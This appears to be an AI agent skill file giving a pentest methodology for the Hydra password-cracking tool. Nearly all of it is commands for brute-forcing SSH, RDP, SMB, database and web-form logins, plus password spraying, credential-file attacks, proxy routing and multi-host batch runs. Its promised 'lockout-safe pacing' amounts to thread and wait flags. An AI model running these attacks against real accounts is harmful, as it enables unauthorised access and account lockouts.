---
name: hydra-brute
description: "hydra: service brute force, lockout-safe pacing, spray modes"
metadata:
  tags: "hydra,brute,password,brute force,password cracking,SSH,FTP,HTTP,SMB,RDP,MySQL,password spraying,credential stuffing"
  category: "tool"
---

# Hydra Online Password Brute-Forcing Methodology

Hydra (THC-Hydra) is the most classic online brute-force tool. Core strengths: **broad protocol coverage** (50+ protocols) + **flexible configuration** (supports user/password lists, single user with multiple passwords, multiple users with a single password) + **fast** (multithreaded concurrency).

Project page: https://github.com/vanhauser-thc/thc-hydra

## Phase 1: Basic Brute-Forcing

```bash
# SSH brute-force
hydra -l admin -P passwords.txt ssh://target.com

# FTP brute-force
hydra -l root -P passwords.txt ftp://target.com

# SMB brute-force
hydra -l administrator -P passwords.txt smb://target.com

# RDP brute-force
hydra -l administrator -P passwords.txt rdp://target.com

# MySQL brute-force
hydra -l root -P passwords.txt mysql://target.com
```

## Phase 2: Username and Password Combinations

```bash
# Single user + password list
hydra -l admin -P top100.txt ssh://target

# User list + single password (password spraying)
hydra -L users.txt -p "P@ssw0rd" ssh://target

# User list + password list
hydra -L users.txt -P passwords.txt ssh://target

# Username = password test
hydra -L users.txt -e nsr ssh://target
# n=null password, s=username as password, r=reversed username

# Credential file (user:pass format)
hydra -C creds.txt ssh://target
```

## Phase 3: HTTP Form Brute-Forcing

```bash
# POST form brute-force
hydra -l admin -P passwords.txt target http-post-form \
  "/login:username=^USER^&password=^PASS^:F=incorrect"

# GET form brute-force
hydra -l admin -P passwords.txt target http-get-form \
  "/login?user=^USER^&pass=^PASS^:F=fail"

# HTTPS form
hydra -l admin -P passwords.txt target https-post-form \
  "/login:user=^USER^&pass=^PASS^:F=error"

# With a Cookie
hydra -l admin -P passwords.txt target http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=fail:H=Cookie: session=abc"
```

## Phase 4: Advanced Options

```bash
# Specify a port
hydra -l admin -P passwords.txt -s 2222 ssh://target

# Control thread count (default 16)
hydra -l admin -P passwords.txt -t 4 ssh://target

# Control wait time
hydra -l admin -P passwords.txt -w 5 ssh://target

# Output to a file
hydra -l admin -P passwords.txt -o results.txt ssh://target

# Resume an interrupted attack
hydra -R

# Verbose output
hydra -l admin -P passwords.txt -V ssh://target

# Use a proxy (HTTP modules use HYDRA_PROXY_HTTP; non-HTTP modules such as SSH use HYDRA_PROXY)
HYDRA_PROXY=socks5://127.0.0.1:1080 hydra -l admin -P passwords.txt ssh://target
```

## Common Pentest Combinations

| Scenario | Command |
|------|------|
| Quick SSH test | `hydra -l root -P top100.txt -t 4 ssh://target` |
| Password spraying | `hydra -L users.txt -p "Company2024!" ssh://target` |
| Web login brute-force | `hydra -l admin -P pass.txt target http-post-form "/login:u=^USER^&p=^PASS^:F=fail"` |
| Database brute-force | `hydra -l sa -P pass.txt mssql://target` |
| Batch SSH | `hydra -L users.txt -P pass.txt -M targets.txt ssh` |
